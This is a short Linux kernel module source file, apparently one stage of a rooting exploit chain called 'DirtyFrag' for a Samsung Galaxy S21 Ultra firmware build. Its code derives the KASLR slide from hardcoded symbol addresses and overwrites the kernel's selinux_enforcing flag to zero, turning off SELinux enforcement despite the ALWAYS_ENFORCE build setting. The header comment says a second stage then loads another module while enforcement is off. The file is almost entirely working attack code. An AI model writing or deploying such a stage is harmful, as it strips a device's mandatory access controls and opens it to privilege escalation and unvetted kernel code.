// SPDX-License-Identifier: GPL-2.0
/* df_fast_stage: DirtyFrag fast carrier for SM-G998B/GXDH (ALWAYS_ENFORCE stock).
 *
 * KASLR is enabled; derive the runtime slide from the module-resolved
 * exported `system_wq` anchor, then clear the live `selinux_enforcing`
 * global used by avc_denied(). This bypasses the compile-time
 * CONFIG_ALWAYS_ENFORCE check without touching policydb/AVC state.
 * The two-stage hook immediately insmods the staged KKO while enforcement
 * is off; module init returns 0 and the module stays loaded.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>

#define LINK_SYSTEM_WQ          0xffffffc011b6f180UL
#define LINK_SELINUX_ENFORCING  0xffffffc011f68538UL

static unsigned long kslide;
static unsigned long enforcing_addr;

static int __init fast_stage_init(void)
{
	u32 val;

	kslide = (unsigned long)&system_wq - LINK_SYSTEM_WQ;
	enforcing_addr = LINK_SELINUX_ENFORCING + kslide;
	*(volatile u32 *)enforcing_addr = 0;
	val = *(volatile u32 *)enforcing_addr;
	pr_info("df_fast_stage: enforcing@0x%lx set to %u (slide=0x%lx)\n",
		enforcing_addr, val, kslide);
	return 0;
}

static void __exit fast_stage_exit(void)
{
}

module_init(fast_stage_init);
module_exit(fast_stage_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("dfroot-s21 GXDH port");
MODULE_DESCRIPTION("DirtyFrag GXDH fast stager: dynamic-slide selinux_enforcing clear");
